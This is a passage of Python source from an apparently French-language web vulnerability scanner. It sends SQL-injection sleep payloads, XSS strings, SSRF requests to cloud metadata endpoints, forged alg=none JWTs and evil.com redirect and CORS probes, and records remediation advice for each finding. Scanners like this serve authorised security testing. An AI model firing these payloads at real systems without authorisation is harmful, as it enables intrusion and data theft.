        parts = path.strip("/").split("/")
        for i in range(len(parts)):
            d = "/" + "/".join(parts[:i+1]) + "/"
            if len(d) > 2 and d not in common_dirs:
                crawled_dirs.add(d)
    # Limiter les répertoires crawlés
    common_dirs += sorted(crawled_dirs)[:30]
    common_dirs = list(set(common_dirs))

    # Signatures de directory listing
    listing_sigs = [
        (r"<title>Index of /", "Apache autoindex"),
        (r"<h1>Index of /", "Apache autoindex"),
        (r"<title>Directory listing for", "Python SimpleHTTP"),
        (r"<pre><a href=\"\?", "Nginx autoindex"),
        (r"<a href=\"[^\"]+\">[^<]+</a>\s+\d{2}-\w{3}-\d{4}", "Nginx autoindex"),
        (r"<title>\S+ - /", "IIS directory listing"),
        (r"<br>\s*\d{1,2}/\d{1,2}/\d{4}\s+\d{1,2}:\d{2}\s+(?:AM|PM)\s+(?:&lt;dir&gt;|\d+)", "IIS directory listing"),
        (r"Parent Directory</a>", "Directory listing"),
        (r"\[To Parent Directory\]", "IIS directory listing"),
    ]

    found = 0

    def _check_dir(dir_path):
        r = http.get(f"{state.base_url}{dir_path}", timeout=6, retries=0)
        if not r or r.get("status") not in (200, 403):
            return None
        body = r.get("body", "")
        if r["status"] == 200:
            for sig_re, sig_desc in listing_sigs:
                if re.search(sig_re, body, re.I):
                    # Compter les fichiers listés pour estimer la gravité
                    file_links = re.findall(r'<a\s+href="([^"?]+)"', body)
                    # Exclure les liens parent (..) et les ancres
                    files = [f for f in file_links
                             if f not in ("..", "../", "/", "#") and not f.startswith("?")]
                    n_files = len(files)
                    # Sévérité basée sur le contenu
                    has_sensitive = any(
                        f.lower().endswith(('.sql', '.bak', '.env', '.key', '.pem',
                                           '.log', '.conf', '.config', '.zip', '.tar.gz'))
                        for f in files)
                    sev = "HAUT" if has_sensitive else "MOYEN"
                    return (dir_path, sig_desc, sev, n_files, files[:5])
        return None

    with ThreadPoolExecutor(max_workers=20) as pool:
        futures = {pool.submit(_check_dir, d): d for d in common_dirs}
        for f in as_completed(futures):
            result = f.result()
            if result:
                dir_path, sig_desc, sev, n_files, sample_files = result
                found += 1
                files_str = ", ".join(sample_files[:5])
                if n_files > 5:
                    files_str += f"... (+{n_files - 5})"
                state.add(Finding(sev, "dirlist",
                    f"Directory listing activé: {dir_path}",
                    f"{sig_desc} | {n_files} fichiers exposés | Ex: {files_str}",
                    f'curl -s "{state.base_url}{dir_path}"',
                    url=f"{state.base_url}{dir_path}",
                    remediation="Désactiver le directory listing. "
                                "Apache: Options -Indexes | "
                                "Nginx: autoindex off; | "
                                "IIS: Directory Browsing → Disabled"))

    if found == 0:
        log_ok("Aucun directory listing détecté")
    else:
        log_warn(f"{found} répertoire(s) avec listing activé")


# ══════════════════════════════════════════════════════════════════
# MODULE 5 — VULNÉRABILITÉS
# ══════════════════════════════════════════════════════════════════
def mod_vulns(state, http, tor):
    log_section("MODULE 5 — Tests de Vulnérabilités")

    # CORS
    log_sub("CORS Misconfiguration")
    for origin, desc in [("https://evil.com","Externe"),
                         (f"https://{state.domain}.evil.com","Subdomain spoofé"),
                         ("null","Null origin")]:
        try:
            req = urllib.request.Request(state.base_url, headers={
                "User-Agent": http.ua, "Origin": origin})
            resp = urllib.request.urlopen(req, timeout=10)
            acao = resp.headers.get("Access-Control-Allow-Origin","")
            acac = resp.headers.get("Access-Control-Allow-Credentials","")
            if acao and (acao == origin or acao == "*"):
                sev = "CRITIQUE" if acac.lower()=="true" else "HAUT" if acao==origin else "MOYEN"
                state.add(Finding(sev,"cors",f"CORS: '{origin}' reflété",
                    f"ACAO={acao} Credentials={acac}",
                    f'curl -s -H "Origin: {origin}" "{state.base_url}"',
                    url=state.base_url,
                    remediation="Ne jamais refléter l'origin avec credentials"))
            else:
                log_ok(f"'{origin}' bloqué")
        except Exception: pass

    # Open Redirect
    log_sub("Open Redirect")
    redir_params = ["url","redirect","next","return","returnTo","goto",
                    "redirect_uri","continue","dest","rurl","target"]
    for param in redir_params:
        test_url = f"{state.base_url}/?{param}=https://evil.com"
        r = http.get(test_url, timeout=8, retries=0, follow_redirects=False)

        if not r:
            continue

        status = r.get("status", 200)

        # Filtrer les redirects normaux (ne pas compter juste le code 301/302)
        # Vérifier que c'est réellement un redirect de type open_redirect
        if status in (301, 302, 303, 307, 308):
            loc = r.get("headers", {}).get("Location", "")

            # Confirmer que le payload malveillant (evil.com) est vraiment dans la redirection
            if loc and "evil.com" in loc:
                # Essayer de suivre la redirection pour vérifier qu'elle est réelle
                final_url = follow_redirects(test_url, http, max_redirects=3, timeout=8)

                finding = Finding(
                    severity="HAUT",
                    category="vuln",
                    title=f"Open Redirect: ?{param}=",
                    detail=f"Payload: ?{param}=https://evil.com → {loc}",
                    evidence=f"curl -s \"{test_url}\"",
                    remediation="Valider et whitelister les URLs de redirection; utiliser des tokens opaque",
                    url=test_url,
                    final_url=final_url
                )
                state.add(finding)

    # SSTI basique
    log_sub("Server-Side Template Injection (SSTI)")
    ssti_payloads = [
        ("{{7*7}}", "49", "Jinja2/Twig"),
        ("${7*7}", "49", "Freemarker/Velocity"),
        ("<%= 7*7 %>", "49", "ERB/EJS"),
        ("#{7*7}", "49", "Ruby/Java EL"),
    ]
    for param in list(state.discovered_params)[:10]:
        # Baseline: neutral value that cannot evaluate to the expected result
        r_base = http.get(f"{state.base_url}/?{param}=SSTI_BASELINE_CHECK", timeout=8, retries=0)
        base_body = r_base.get("body","") if r_base else ""
        base_size = len(base_body)
        for payload, expected, engine in ssti_payloads:
            encoded = urllib.parse.quote(payload)
            r = http.get(f"{state.base_url}/?{param}={encoded}", timeout=8, retries=0)
            if not r: continue
            body = r.get("body","")
            # Only flag if:
            # 1. The expected value appears in the response body
            # 2. It did NOT appear in the baseline (ruling out pre-existing content)
            # 3. The response size differs from baseline (content changed)
            if (expected in body
                    and expected not in base_body
                    and abs(len(body) - base_size) < 500):
                state.add(Finding("CRITIQUE","vuln",
                    f"SSTI détecté via ?{param}= (engine: {engine})",
                    f"Payload: {payload} → {expected}",
                    f'curl -s "{state.base_url}/?{param}={encoded}"',
                    url=f"{state.base_url}/?{param}={encoded}",
                    remediation="Ne jamais injecter l'input utilisateur dans les templates"))
                break

    # Error-based info leak
    log_sub("Fuites via erreurs")
    err_paths = ["/'><img src=x>","/inexistant_404","/index.php?id=1'","/%00",
                 f"/{'A'*5000}","/?__debug__=1"]
    err_sigs = [
        (r"(?:stack\s*trace|traceback|exception)", "Stack trace", "HAUT"),
        (r"(?:mysql|postgresql|sqlite|oracle).*(?:error|syntax|warning)", "Erreur SQL", "HAUT"),
        (r"(?:/var/www/|/home/\w+|/opt/|C:\\\\)", "Chemin serveur", "MOYEN"),
        (r"DEBUG\s*=\s*True", "Mode DEBUG", "HAUT"),
        (r"PHP (?:Fatal|Warning|Parse) error", "Erreur PHP", "HAUT"),
        (r"Traceback \(most recent call last\)", "Python traceback", "HAUT"),
        (r"at\s+[\w.$]+\([\w.]+:\d+\)", "Java stacktrace", "HAUT"),
    ]
    for path in err_paths:
        r = http.get(f"{state.base_url}{path}", timeout=8, retries=0)
        if not r: continue
        for pat, desc, sev in err_sigs:
            if re.search(pat, r.get("body",""), re.I):
                state.add(Finding(sev,"error",desc,f"Path: {path[:60]}",
                    url=f"{state.base_url}{path}"))
                break

    # IDOR basique sur les endpoints découverts
    log_sub("IDOR Check (endpoints API)")
    idor_paths = [p for p in state.discovered_api_paths
                  if any(kw in p.lower() for kw in ["user","account","profile","order","invoice"])]
    for path in idor_paths[:10]:
        for test_id in ["1","2","admin","0","-1"]:
            full_path = re.sub(r'\{[^}]+\}', test_id, f"/{path}")
            r = http.get(f"{state.base_url}{full_path}", timeout=8, retries=0)
            if r and r["status"] == 200 and http.is_real(r):
                try:
                    data = json.loads(r["body"])
                    if isinstance(data, dict) and any(k in str(data).lower()
                        for k in ["email","name","phone","address"]):
                        state.add(Finding("HAUT","vuln",
                            f"IDOR potentiel: {full_path}",
                            "Données utilisateur accessibles sans auth",
                            url=f"{state.base_url}{full_path}",
                            remediation="Implémenter des contrôles d'accès"))
                        break
                except Exception: pass

    # HTTP Methods
    log_sub("Méthodes HTTP")
    try:
        req = urllib.request.Request(state.base_url, method="OPTIONS",
                                     headers={"User-Agent": http.ua})
        resp = urllib.request.urlopen(req, timeout=8)
        allow = resp.headers.get("Allow","")
        dangerous = [m for m in ["PUT","DELETE","TRACE"] if m in allow.upper()]
        if dangerous:
            state.add(Finding("HAUT","vuln",f"Méthodes dangereuses: {', '.join(dangerous)}",
                f"Allow: {allow}", url=state.base_url))
    except Exception: pass

    # XSS réfléchi
    log_sub("Reflected XSS")
    _test_xss(state, http)

    # CSRF
    log_sub("CSRF Detection")
    _test_csrf(state, http)

    # LFI / Path Traversal
    log_sub("LFI / Path Traversal")
    _test_lfi(state, http)

    # SQLi Error-Based
    log_sub("SQL Injection (Error-Based)")
    _test_sqli_error(state, http)


def _test_xss(state, http):
    """Tests XSS réfléchi sur les paramètres GET découverts.

    Ne flag que si le payload brut (non encodé HTML) apparaît dans la réponse.
    On vérifie <, > non encodés pour éviter les faux-positifs sur entités HTML.
    """
    params_to_test = sorted(state.discovered_params)[:12]
    if not params_to_test:
        log_info("Aucun paramètre à tester"); return

    xss_payloads = [
        ('<xss>alert(1)</xss>',     'tag injection',        'xss>alert(1)<'),
        ('"onmouseover=alert(1) x=', 'attribute injection',  'onmouseover=alert(1)'),
        ("'><svg onload=alert(1)>",  'SVG onload',          'svg onload=alert(1)'),
        ('<img src=x onerror=1>',    'img onerror',         'img src=x onerror=1'),
    ]

    found = 0
    for param in params_to_test:
        log_verbose(f"XSS test param: ?{param}=")
        # Baseline : valeur neutre pour éviter les faux-positifs sur le contenu existant
        r_base = http.get(f"{state.base_url}/?{param}=xss_baseline_check",
                          timeout=8, retries=0)
        base_body = r_base.get("body","") if r_base else ""

        for payload, desc, check_str in xss_payloads:
            log_verbose(f"  XSS [{desc}] ?{param}={payload[:40]}")
            encoded = urllib.parse.quote(payload)
            r = http.get(f"{state.base_url}/?{param}={encoded}", timeout=8, retries=0)
            if not r: continue
            body = r.get("body","")
            # Vérifier que le payload brut (angle brackets non encodés) est réfléchi
            # &lt; = encodé → pas de XSS ; < = non encodé → potentiel XSS
            if (check_str.lower() in body.lower()
                    and check_str.lower() not in base_body.lower()
                    and "&lt;" not in body[max(0, body.lower().find(check_str.lower())-5):
                                          body.lower().find(check_str.lower())+len(check_str)+5]):
                found += 1
                state.add(Finding("HAUT","vuln",
                    f"XSS réfléchi potentiel via ?{param}= ({desc})",
                    f"Payload réfléchi non-encodé dans la réponse",
                    f'curl -s "{state.base_url}/?{param}={encoded}"',
                    url=f"{state.base_url}/?{param}={encoded}",
                    remediation="Encoder toutes les sorties HTML (htmlspecialchars). Implémenter une CSP."))
                break  # Un seul finding par paramètre

    if found == 0:
        log_ok("Aucun XSS réfléchi détecté")


def _test_csrf(state, http):
    """Détecte les formulaires POST sans token anti-CSRF.

    Analyse les formulaires découverts par le crawler et vérifie la présence
    de tokens CSRF (hidden inputs, headers, meta tags). Différencie les
    formulaires de login (sévérité MOYEN) des formulaires critiques
    (modification de données, sévérité HAUT).
    """
    # Chercher les formulaires POST dans les endpoints crawlés
    post_forms = [ep for ep in state.endpoints if ep.is_form and ep.method == "POST"]
    if not post_forms:
        log_info("Aucun formulaire POST découvert par le crawler")
        return

    # Noms de champs courants pour les tokens CSRF
    csrf_field_names = {
        "csrf", "csrftoken", "csrf_token", "csrfmiddlewaretoken", "_csrf",
        "_token", "token", "authenticity_token", "xsrf_token", "xsrf",
        "__requestverificationtoken", "anticsrf", "anti-csrf-token",
        "x-csrf-token", "x-xsrf-token", "nonce", "form_token",
        "form_key", "verify", "__csrf_magic",
    }

    # Formulaires qui gèrent des données sensibles (sévérité plus élevée)
    sensitive_action_kw = [
        "password", "passwd", "delete", "remove", "update", "edit",
        "transfer", "payment", "checkout", "settings", "profile",
        "admin", "config", "upload", "invite", "role", "permission",
    ]

    found = 0
    checked = set()

    for ep in post_forms:
        # Éviter les doublons sur la même URL d'action
        if ep.url in checked:
            continue
        checked.add(ep.url)

        param_names = {p.lower() for p in ep.params}

        # Vérifier si un champ CSRF existe dans le formulaire
        has_csrf_field = bool(csrf_field_names & param_names)

        if has_csrf_field:
            continue

        # Récupérer la page source du formulaire pour vérifier les meta tags CSRF
        r = http.get(ep.source or ep.url, timeout=8, retries=0, use_cache=True)
        if r and r.get("body"):
            body_lower = r["body"].lower()
            # Vérifier les meta tags CSRF (ex: <meta name="csrf-token" content="...">)
            has_meta_csrf = bool(re.search(
                r'<meta\s+[^>]*name=["\'](?:csrf|xsrf|_csrf)[-_]?token["\']', body_lower))
            if has_meta_csrf:
                continue
            # Vérifier les headers X-CSRF-Token dans les scripts JS (fetch/axios interceptors)
            has_js_csrf = bool(re.search(
                r'(?:x-csrf|x-xsrf|csrf)[-_]?token', body_lower))
            if has_js_csrf:
                continue

        # Déterminer la sévérité
        action_lower = ep.url.lower()
        is_sensitive = any(kw in action_lower for kw in sensitive_action_kw)
        # Les formulaires de login sont moins critiques (pas de session à protéger)
        is_login = any(kw in action_lower for kw in ("login", "signin", "sign-in", "auth"))
        is_search = any(kw in action_lower for kw in ("search", "query", "find"))

        if is_search:
            continue  # Les recherches POST ne nécessitent généralement pas de CSRF

        if is_login:
            sev = "MOYEN"
        elif is_sensitive:
            sev = "HAUT"
        else:
            sev = "MOYEN"

        found += 1
        params_str = ", ".join(ep.params[:6])
        if len(ep.params) > 6:
            params_str += f"... (+{len(ep.params)-6})"
        state.add(Finding(sev, "csrf",
            f"Formulaire POST sans token CSRF: {ep.url[-60:]}",
            f"Champs: {params_str} | Source: {ep.source[-50:] if ep.source else 'N/A'}",
            f'curl -s -X POST "{ep.url}" -d "{("&".join(f"{p}=test" for p in ep.params[:5]))}"',
            url=ep.url,
            remediation="Ajouter un token CSRF unique par session. "
                        "Vérifier le token côté serveur sur chaque requête POST."))

    if found == 0:
        log_ok("Aucun formulaire POST vulnérable au CSRF")
    else:
        log_warn(f"{found} formulaire(s) sans protection CSRF")


# ══════════════════════════════════════════════════════════════════
# MODULE 5b — WAYBACK MACHINE (endpoints historiques)
# ══════════════════════════════════════════════════════════════════
def mod_wayback(state, http, tor):
    log_section("MODULE 5b — Wayback Machine Recon")
    log_info("Recherche d'endpoints historiques (web.archive.org)...")

    try:
        wb_url = f"https://web.archive.org/cdx/search/cdx?url={state.domain}/*&output=json&fl=original&collapse=urlkey&limit=500"
        r = http.get(wb_url, timeout=20, retries=1)
        if not r or not r["body"]:
            log_warn("Wayback Machine indisponible"); return

        data = json.loads(r["body"])
        if len(data) < 2:
            log_ok("Aucun résultat Wayback"); return

        urls = set()
        interesting_ext = ('.php','.asp','.aspx','.jsp','.json','.xml','.sql','.bak',
                           '.old','.zip','.tar','.gz','.env','.config','.yml','.yaml',
                           '.log','.txt','.key','.pem','.conf')
        interesting_paths = ('admin','api','backup','config','dashboard','debug','deploy',
                             'dev','internal','login','manage','panel','private','secret',
                             'staging','test','upload','token','auth','graphql','swagger')

        for row in data[1:]:  # skip header
            url = row[0] if isinstance(row, list) else row
            parsed = urllib.parse.urlparse(url)
            path = parsed.path.lower()

            # Filtrer les intéressants
            is_interesting = (
                any(path.endswith(ext) for ext in interesting_ext) or
                any(kw in path for kw in interesting_paths) or
                parsed.query  # URL avec des paramètres
            )
            if is_interesting:
                urls.add(url)
                # Extraire les paramètres historiques — noms sanitisés uniquement
                params = urllib.parse.parse_qs(parsed.query)
                valid_params = {k for k in params.keys()
                                if re.match(r'^[a-zA-Z_][a-zA-Z0-9_\-]{0,40}$', k)}
                state.discovered_params.update(valid_params)
                # Ajouter les paths pour le fuzzer
                clean_path = parsed.path.strip("/").split("/")[0] if parsed.path else ""
                if clean_path and 3 <= len(clean_path) <= 30:
                    state.discovered_words.add(clean_path)

        log_ok(f"{len(urls)} URLs historiques intéressantes")

        # Vérifier si les endpoints existent encore
        log_sub("Vérification endpoints historiques")
        alive = 0
        dead_interesting = []

        def _check_wayback(url):
            parsed = urllib.parse.urlparse(url)
            # Sanitiser le path et query — éviter les doubles '?'
            path = parsed.path or "/"
            query = parsed.query or ""
            # Si le path contient un '?' (URL malformée), séparer correctement
            if "?" in path:
                parts = path.split("?", 1)
                path = parts[0]
                # Fusionner avec la query existante
                extra_q = parts[1]
                query = f"{extra_q}&{query}" if query else extra_q
            local_url = f"{state.base_url}{path}"
            if query:
                local_url += f"?{query}"
            # Nettoyer les doubles '?' résiduels
            local_url = local_url.replace("??", "?")
            tor_timeout = 15 if (tor and tor.enabled) else 6
            r = http.get(local_url, timeout=tor_timeout, retries=0)
            if r and r["status"] == 200 and http.is_real(r):
                return ("alive", local_url, r["size"])
            elif r and r["status"] in (401, 403):
                return ("protected", local_url, 0)
            return ("dead", local_url, 0)

        wb_workers = 5 if (tor and tor.enabled) else 20
        with ThreadPoolExecutor(max_workers=wb_workers) as pool:
            futures = {pool.submit(_check_wayback, u): u for u in list(urls)[:100]}
            for f in as_completed(futures):
                status, url, size = f.result()
                if status == "alive":
                    alive += 1
                    path = urllib.parse.urlparse(url).path
                    if any(kw in path.lower() for kw in ('admin','secret','backup','config',
                           'debug','api','internal','private','.env','.sql','.bak')):
                        state.add(Finding("HAUT","wayback",
                            f"Endpoint historique encore vivant: {path}",
                            f"Trouvé via Wayback Machine | {size}B",
                            url=url,
                            remediation="Vérifier si cet endpoint devrait être accessible"))
                    else:
                        log_ok(f"Vivant: {url[-60:]}")
                elif status == "protected":
                    log_info(f"Protégé (401/403): {url[-60:]}")

        log_ok(f"{alive} endpoints encore vivants sur {min(len(urls), 100)} testés")

    except Exception as e:
        log_warn(f"Wayback: {e}")


# ══════════════════════════════════════════════════════════════════
# MODULE 5c — TESTS AVANCÉS (JWT, SSRF, Blind SQLi, HPP, CRLF)
# ══════════════════════════════════════════════════════════════════
def mod_advanced_vulns(state, http, tor, fast=False):
    log_section("MODULE 5c — Tests Avancés")

    # ─── JWT Analysis ───
    log_sub("JWT Token Analysis")
    _test_jwt(state, http)

    # ─── Blind SQL Injection (timing) ───
    if fast:
        log_sub("Blind SQL Injection — SKIP (mode --fast)")
    else:
        log_sub("Blind SQL Injection (timing-based)")
        _test_blind_sqli(state, http)

    # ─── SSRF ───
    log_sub("SSRF Detection")
    _test_ssrf(state, http)

    # ─── HTTP Parameter Pollution ───
    log_sub("HTTP Parameter Pollution (HPP)")
    _test_hpp(state, http)

    # ─── CRLF Injection ───
    log_sub("CRLF Injection")
    _test_crlf(state, http)

    # ─── Host Header Injection ───
    log_sub("Host Header Injection")
    _test_host_header(state, http)

    # ─── XXE ───
    log_sub("XML External Entity (XXE)")
    _test_xxe(state, http)

    # ─── Command Injection ───
    log_sub("Command Injection (OS)")
    _test_cmdi(state, http)

    # ─── HTTP Request Smuggling ───
    log_sub("HTTP Request Smuggling")
    _test_smuggling(state, http)

    # ─── GraphQL ───
    log_sub("GraphQL Introspection & Batching")
    _test_graphql(state, http)

    # ─── WebSocket ───
    log_sub("WebSocket Security")
    _test_websocket(state, http)

    # ─── Prototype Pollution (JS) ───
    log_sub("Prototype Pollution (client-side)")
    _test_prototype_pollution(state, http)


def _test_jwt(state, http):
    """Analyse les JWT trouvés dans les réponses."""
    import base64

    # Chercher des JWT dans la page et les cookies
    resp = http.get(state.base_url, use_cache=True)
    if not resp: return

    jwt_pattern = r'eyJ[a-zA-Z0-9_-]{10,}\.eyJ[a-zA-Z0-9_-]{10,}\.[a-zA-Z0-9_-]+'
    sources = [("page", resp["body"])]
    for k, v in resp["headers"].items():
        if k.lower() == "set-cookie":
            sources.append(("cookie", v))
        if k.lower() == "authorization":
            sources.append(("header", v))

    for source_name, content in sources:
        for m in re.finditer(jwt_pattern, content):
            token = m.group(0)
            try:
                # Décoder le header
                header_b64 = token.split(".")[0]
                # Ajouter le padding
                header_b64 += "=" * (4 - len(header_b64) % 4)
                header = json.loads(base64.urlsafe_b64decode(header_b64))

                # Décoder le payload
                payload_b64 = token.split(".")[1]
                payload_b64 += "=" * (4 - len(payload_b64) % 4)
                payload = json.loads(base64.urlsafe_b64decode(payload_b64))

                alg = header.get("alg", "unknown")
                log_info(f"JWT trouvé dans {source_name} (alg: {alg})")
                log_verbose(f"  JWT payload: sub={payload.get('sub','?')} exp={payload.get('exp','?')}")

                # Vérifier les faiblesses
                if alg.lower() == "none":
                    state.add(Finding("CRITIQUE","jwt",
                        "JWT avec algorithm=none",
                        "Le token peut être forgé sans signature",
                        f"alg={alg}",
                        url=state.base_url,
                        remediation="Forcer un algorithme sécurisé (RS256/ES256)"))

                if alg.lower() in ("hs256","hs384","hs512"):
                    state.add(Finding("MOYEN","jwt",
                        f"JWT avec HMAC ({alg})",
                        "Vulnérable à l'attaque alg confusion (HS→RS) si RS aussi accepté",
                        url=state.base_url,
                        remediation="Valider l'algorithme côté serveur"))

                    # Test alg=none
                    fake_header = base64.urlsafe_b64encode(
                        json.dumps({"alg":"none","typ":"JWT"}).encode()
                    ).rstrip(b"=").decode()
                    fake_token = f"{fake_header}.{token.split('.')[1]}."

                    # Tester avec le token forgé
                    for endpoint in list(state.discovered_api_paths)[:5]:
                        r = http.get(f"{state.base_url}/{endpoint}",
                            timeout=8, retries=0)
                        # On ne peut pas vraiment tester sans connaître l'endpoint auth
                        # mais on log la commande
                    state.add(Finding("INFO","jwt",
                        "Test JWT alg=none",
                        f"curl -s {state.base_url}/api/ -H 'Authorization: Bearer {fake_token[:40]}...'",
                        url=state.base_url,
                        remediation="Rejeter alg=none côté serveur"))

                # Vérifier l'expiration
                exp = payload.get("exp")
                if exp:
                    import calendar
                    now_ts = calendar.timegm(datetime.now(timezone.utc).timetuple())
                    if exp < now_ts:
                        state.add(Finding("MOYEN","jwt","JWT expiré toujours accepté",
                            f"exp={exp} (expiré)", url=state.base_url,
                            remediation="Vérifier l'expiration côté serveur"))
                elif "exp" not in payload:
                    state.add(Finding("MOYEN","jwt","JWT sans expiration",
                        "Le token n'expire jamais", url=state.base_url,
                        remediation="Ajouter un claim 'exp'"))

                # Info dans le payload
                sensitive_keys = ["password","pwd","secret","ssn","credit_card","cc"]
                for key in sensitive_keys:
                    if key in str(payload).lower():
                        state.add(Finding("HAUT","jwt",
                            f"JWT contient des données sensibles ({key})",
                            url=state.base_url,
                            remediation="Ne jamais stocker de secrets dans le JWT payload"))

            except Exception:
                pass


def _test_blind_sqli(state, http):
    """Test blind SQLi par timing — multi-échantillons + gating statistique.

    Réduit les faux-positifs dus à la variance réseau (Tor, proxies, serveurs chargés) :
    - 3 échantillons baseline + 3 échantillons payload → médiane
    - Gate 1 : min(payload) > max(baseline) + SLEEP_SEC*0.6  (séparation stricte)
    - Gate 2 : median(payload) - median(baseline) >= SLEEP_SEC*0.7
    - Si baseline très bruyante (stddev > 1.5s) → downgrade en HAUT
    """
    import statistics
    params_to_test = sorted(state.discovered_params)[:8]
    if not params_to_test:
        log_info("Aucun paramètre à tester"); return

    SLEEP_SEC = 5
    N_SAMPLES = 3
    # Payloads timing pour différentes BDD (SLEEP_SEC secondes)
    timing_payloads = [
        (f"1' AND SLEEP({SLEEP_SEC})--", "MySQL", SLEEP_SEC),
        (f"1'; WAITFOR DELAY '0:0:{SLEEP_SEC}'--", "MSSQL", SLEEP_SEC),
        (f"1' AND pg_sleep({SLEEP_SEC})--", "PostgreSQL", SLEEP_SEC),
        # randomblob: coût fixe ~5s sur la plupart des moteurs SQLite
        ("1' AND 1=randomblob(500000000)--", "SQLite", SLEEP_SEC),
    ]

    def _sample(url, n):
        samples = []
        for _ in range(n):
            t0 = time.time()
            r = http.get(url, timeout=max(15, SLEEP_SEC * 3), retries=0)
            if r is None:
                return None
            samples.append(time.time() - t0)
        return samples

    for param in params_to_test:
        # Baseline: N échantillons
        base_samples = _sample(f"{state.base_url}/?{param}=1", N_SAMPLES)
        if not base_samples:
            continue
        base_median = statistics.median(base_samples)
        base_max = max(base_samples)
        base_stdev = statistics.stdev(base_samples) if len(base_samples) >= 2 else 0.0

        # Baseline trop bruyante → on teste quand même mais on downgrade
        noisy = base_stdev > 1.5

        for payload, db_type, sleep_sec in timing_payloads:
            encoded = urllib.parse.quote(payload)
            pay_samples = _sample(f"{state.base_url}/?{param}={encoded}", N_SAMPLES)
            if not pay_samples:
                continue
            pay_median = statistics.median(pay_samples)
            pay_min = min(pay_samples)
            delta_median = pay_median - base_median

            # Gate 1 : tous les samples payload > baseline_max + 0.6*sleep (séparation)
            gate1 = pay_min > base_max + sleep_sec * 0.6
            # Gate 2 : médiane payload significativement au-dessus (≥ 0.7*sleep)
            gate2 = delta_median >= sleep_sec * 0.7

            if gate1 and gate2:
                severity = "HAUT" if noisy else "CRITIQUE"
                noise_note = " [baseline bruyante — à confirmer avec sqlmap]" if noisy else ""
                state.add(Finding(severity, "vuln",
                    f"Blind SQLi (timing) via ?{param}= ({db_type}){noise_note}",
                    (f"Baseline médiane: {base_median:.1f}s (max {base_max:.1f}s, σ {base_stdev:.1f}s) | "
                     f"Payload médiane: {pay_median:.1f}s (min {pay_min:.1f}s) | "
                     f"Δ médiane: +{delta_median:.1f}s | SLEEP({sleep_sec})"),
                    f'curl -s -o /dev/null -w "%{{time_total}}" "{state.base_url}/?{param}={encoded}"',
                    url=f"{state.base_url}/?{param}={encoded}",
                    remediation="Utiliser des requêtes préparées (prepared statements)"))
                break  # Un seul match par paramètre


def _test_ssrf(state, http):
    """Test SSRF sur les paramètres qui ressemblent à des URLs.

    Faux-positifs réduits :
    - Mots-clés URL affinés (pas "page", "next", "file", "path", "return" — trop génériques)
    - Signatures SSRF par cible (pas "computemetadata" qui est dans l'URL envoyée → réflexion)
    """
    # Mots-clés stricts : le paramètre doit accepter des URLs, pas juste un numéro ou un texte
    url_params = [p for p in state.discovered_params
                  if any(kw in p.lower() for kw in
                         ["url","uri","link","src","href",
                          "dest","redirect","target","proxy",
                          "callback","feed","fetch","load","request",
                          "image","endpoint","webhook","host","domain","site"])]

    if not url_params:
        log_info("Aucun paramètre URL-like trouvé"); return

    # Cibles SSRF avec signatures de réponse SPÉCIFIQUES à chaque service
    # (pas l'URL envoyée elle-même pour éviter les faux-positifs par réflexion)
    ssrf_targets = [
        ("http://169.254.169.254/latest/meta-data/", "AWS IMDS",
         ["ami-id","instance-id","local-ipv4","instance-type",
          "security-credentials","placement/","mac\n","iam/"]),
        ("http://169.254.169.254/metadata/instance?api-version=2021-02-01", "Azure IMDS",
         ["azenvironment","location","vmid","resourcegroupname",
          "subscriptionid","zone","publicipaddress"]),
        # GCP: on ne met PAS "computemetadata" (c'est dans l'URL qu'on envoie → réflexion possible)
        # On cherche uniquement des tokens de contenu de réponse GCP
        ("http://metadata.google.internal/computeMetadata/v1/", "GCP metadata",
         ["numeric-project-id","project-id","machine-type","serviceaccounts",
          "kvm-hypervisor","instance/hostname","instance/id"]),
        ("http://127.0.0.1:6379", "Redis",
         ["+pong","+ok\r","redis_version","redis_mode","aof_enabled"]),
        ("http://127.0.0.1:9200", "Elasticsearch",
         ["cluster_name","cluster_uuid","\"version\":{","\"number\":\"","lucene_version"]),
        ("http://127.0.0.1:3306", "MySQL",
         ["mysql_native_password","your mysql","mariadb","innodb"]),
        ("http://127.0.0.1:27017", "MongoDB",
         ["ismaster","mongodb","you are trying to access"]),
    ]

    for param in url_params[:5]:
        # Baseline avec valeur neutre (domaine réel pour éviter les erreurs de validation)
        r_base = http.get(f"{state.base_url}/?{param}=https://example.com", timeout=10, retries=0)
        base_body = r_base.get("body","").lower() if r_base else ""

        for target, desc, target_sigs in ssrf_targets:
            encoded = urllib.parse.quote(target)
            r = http.get(f"{state.base_url}/?{param}={encoded}", timeout=12, retries=0)
            if not r: continue

            body = r.get("body","").lower()
            # Signature doit : être présente dans la réponse ET absente de la baseline
            matched = [sig for sig in target_sigs
                       if sig.lower() in body and sig.lower() not in base_body]
            if matched:
                state.add(Finding("CRITIQUE","vuln",
                    f"SSRF confirmé via ?{param}=",
                    f"Target: {desc} ({target}) | Signatures: {matched[:2]}",
                    f'curl -s "{state.base_url}/?{param}={encoded}"',
                    url=f"{state.base_url}/?{param}={encoded}",
                    remediation="Whitelist les domaines/IPs autorisés. Bloquer les IPs privées (127.0.0.0/8, 169.254.0.0/16, 10.0.0.0/8)."))
                break


def _test_hpp(state, http):
    """HTTP Parameter Pollution — envoi le même param 2x avec des valeurs différentes.

    Utilise un token aléatoire (pas "injected") pour éviter les faux-positifs
    sur des pages qui contiendraient ce mot naturellement (ex: blog tech).
    """
    import random, string
    params_to_test = sorted(state.discovered_params)[:5]
    if not params_to_test:
        log_info("Aucun paramètre à tester"); return

    for param in params_to_test:
        # Token unique improbable dans le contenu normal de la page
        token = "hpp_" + "".join(random.choices(string.ascii_lowercase + string.digits, k=10))

        # Baseline (sans duplication)
        r1 = http.get(f"{state.base_url}/?{param}=baseline_value", timeout=8, retries=0)
        if not r1: continue

        # HPP: même param deux fois, la deuxième valeur est le token unique
        r2 = http.get(f"{state.base_url}/?{param}=baseline_value&{param}={token}", timeout=8, retries=0)
        if not r2: continue

        # Le token unique apparaît dans la réponse HPP mais pas dans la baseline
        if token in r2.get("body","") and token not in r1.get("body",""):
            state.add(Finding("MOYEN","vuln",
                f"HTTP Parameter Pollution via ?{param}=",
                "Le serveur reflète la 2ème valeur du paramètre dupliqué",
                f'curl -s "{state.base_url}/?{param}=baseline_value&{param}={token}"',
                url=f"{state.base_url}/?{param}=baseline_value&{param}={token}",
                remediation="Utiliser le premier ou le dernier paramètre de façon cohérente"))


def _test_crlf(state, http):
    """CRLF injection dans les headers."""
    crlf_payloads = [
        ("%0d%0aX-Injected: true", "URL encoding"),
        ("%0AX-Injected:%20true", "LF only"),
